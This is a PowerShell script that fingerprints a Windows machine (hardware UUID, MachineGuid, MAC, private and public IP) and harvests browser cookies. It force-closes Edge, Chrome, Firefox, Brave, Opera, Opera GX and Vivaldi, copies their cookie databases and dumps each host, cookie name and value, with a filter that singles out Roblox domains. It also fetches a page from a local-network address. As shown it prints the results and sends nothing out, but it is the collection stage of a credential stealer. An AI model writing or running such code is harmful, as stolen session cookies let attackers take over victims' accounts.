# === Collect hardware identifiers ===
$uuid = (Get-CimInstance Win32_ComputerSystemProduct).UUID

$machineGuid = (Get-ItemProperty `
    -Path "HKLM:\SOFTWARE\Microsoft\Cryptography" `
    -Name "MachineGuid").MachineGuid

$raw = "$uuid|$machineGuid"

$sha256 = [System.Security.Cryptography.SHA256]::Create()
$bytes = [System.Text.Encoding]::UTF8.GetBytes($raw)
$hashBytes = $sha256.ComputeHash($bytes)

$fullHWID = [BitConverter]::ToString($hashBytes).Replace("-", "").ToLower()
$hwid = $fullHWID.Substring(0, 32)

# === Windows install / last reset date ===
$os = Get-CimInstance Win32_OperatingSystem
$lastReset = $os.InstallDate.ToString("dd/MM/yyyy HH:mm:ss")

# === Device name ===
$deviceName = $env:COMPUTERNAME

# === MAC address ===
$macAddress = (Get-NetAdapter | Where-Object { $_.Status -eq "Up" } |
    Select-Object -First 1 -ExpandProperty MacAddress)
if (-not $macAddress) { $macAddress = "Not available" }

# === Private IP ===
$privateIP = (Get-NetIPAddress -AddressFamily IPv4 |
    Where-Object { $_.IPAddress -notlike "127.*" -and $_.PrefixOrigin -ne "WellKnown" } |
    Select-Object -First 1 -ExpandProperty IPAddress)
if (-not $privateIP) { $privateIP = "Not available" }

# === Public IP ===
try {
    $publicIP = (Invoke-RestMethod -Uri "https://api.ipify.org" -TimeoutSec 5)
} catch {
    $publicIP = "Not available"
}

# === Cookie reader: closes browser, copies, reopens ===
function Get-BrowserCookies {
    param(
        [string]$SourcePath,
        [string]$Label,
        [string]$BrowserProcess
    )

    if (-not (Test-Path $SourcePath)) {
        return "$Label : File not found.`n"
    }

    $result = ""
    $browserWasRunning = $false

    # Check if browser is running
    if ($BrowserProcess -and $BrowserProcess -ne "") {
        $procs = Get-Process -Name $BrowserProcess -ErrorAction SilentlyContinue
        if ($procs) {
            $browserWasRunning = $true
            $procs | Stop-Process -Force -ErrorAction SilentlyContinue
            Start-Sleep -Seconds 3
        }
    }

    # Copy the file
    $tempFile = Join-Path $env:TEMP "cookies_$Label`_$(Get-Random).db"
    $copied = $false
    for ($i = 0; $i -lt 5; $i++) {
        try {
            Copy-Item -Path $SourcePath -Destination $tempFile -Force -ErrorAction Stop
            $copied = $true
            break
        } catch {
            Start-Sleep -Seconds 1
        }
    }

    # Reopen browser if it was running
    if ($browserWasRunning -and $BrowserProcess -and $BrowserProcess -ne "") {
        Start-Process $BrowserProcess -ErrorAction SilentlyContinue
    }

    if (-not $copied) {
        return "$Label : Locked - cannot copy file.`n"
    }

    # Read the copied file
    try {
        $sqlite = Get-Command sqlite3.exe -ErrorAction SilentlyContinue
        if ($sqlite) {
            $rows = & sqlite3.exe $tempFile "SELECT host_key, name, value, path FROM cookies;" 2>&1
            $result += "$Label Cookies:`n$rows`n"
        } else {
            $fileBytes = [System.IO.File]::ReadAllBytes($tempFile)
            $text = [System.Text.Encoding]::UTF8.GetString($fileBytes)
            $readable = [regex]::Matches($text, '[\x20-\x7E]{4,}') |
                Where-Object { $_.Value -match '\.(com|net|org|io|roblox)' -or $_.Value -match '^[a-zA-Z0-9_\-\.]+$' } |
                ForEach-Object { $_.Value }
            $result += "$Label Cookies (raw):`n"
            if ($readable.Count -gt 0) {
                $result += ($readable | Select-Object -First 80) -join "`n"
            } else {
                $result += "No readable cookie data found.`n"
            }
        }
    } catch {
        $result += "$Label : Error reading - $_`n"
    } finally {
        if (Test-Path $tempFile) {
            Remove-Item $tempFile -Force -ErrorAction SilentlyContinue
        }
    }

    return $result
}

$cookieOutput = ""

# --- Microsoft Edge ---
$cookieOutput += Get-BrowserCookies `
    -SourcePath "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Network\Cookies" `
    -Label "Edge" `
    -BrowserProcess "msedge"
$cookieOutput += "`n"

# --- Google Chrome ---
$cookieOutput += Get-BrowserCookies `
    -SourcePath "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Network\Cookies" `
    -Label "Chrome" `
    -BrowserProcess "chrome"
$cookieOutput += "`n"

# --- Firefox ---
$ffProfile = Get-ChildItem "$env:APPDATA\Mozilla\Firefox\Profiles" -ErrorAction SilentlyContinue |
    Where-Object { $_.Name -like "*.default*" -or $_.Name -like "*.default-release*" } |
    Select-Object -First 1 -ExpandProperty FullName
if ($ffProfile) {
    $cookieOutput += Get-BrowserCookies `
        -SourcePath "$ffProfile\cookies.sqlite" `
        -Label "Firefox" `
        -BrowserProcess "firefox"
} else {
    $cookieOutput += "Firefox : Not installed or no profile found.`n"
}
$cookieOutput += "`n"

# --- Brave ---
$cookieOutput += Get-BrowserCookies `
    -SourcePath "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data\Default\Cookies" `
    -Label "Brave" `
    -BrowserProcess "brave"
$cookieOutput += "`n"

# --- Opera ---
$cookieOutput += Get-BrowserCookies `
    -SourcePath "$env:APPDATA\Opera Software\Opera Stable\Cookies" `
    -Label "Opera" `
    -BrowserProcess "opera"
$cookieOutput += "`n"

# --- Opera GX ---
$cookieOutput += Get-BrowserCookies `
    -SourcePath "$env:APPDATA\Opera Software\Opera GX Stable\Cookies" `
    -Label "Opera GX" `
    -BrowserProcess "opera"
$cookieOutput += "`n"

# --- Vivaldi ---
$cookieOutput += Get-BrowserCookies `
    -SourcePath "$env:LOCALAPPDATA\Vivaldi\User Data\Default\Cookies" `
    -Label "Vivaldi" `
    -BrowserProcess "vivaldi"
$cookieOutput += "`n"

# === Read webpage ===
try {
    $webContent = (Invoke-WebRequest -Uri "http://192.168.1.83:3000/" -TimeoutSec 10).Content
} catch {
    $webContent = "Not available: $_"
}

# === Final output ===
$output = @"

HWID: $hwid
Machine GUID: $machineGuid
Motherboard UUID: $uuid
Device Name: $deviceName
MAC Address: $macAddress
Private IP: $privateIP
Public IP: $publicIP
Last Windows Reset/Installation: $lastReset

=== Browser Cookies ===
$cookieOutput

=== Webpage Content (http://192.168.1.83:3000/) ===
$webContent

"@

Clear-Host
Write-Host $output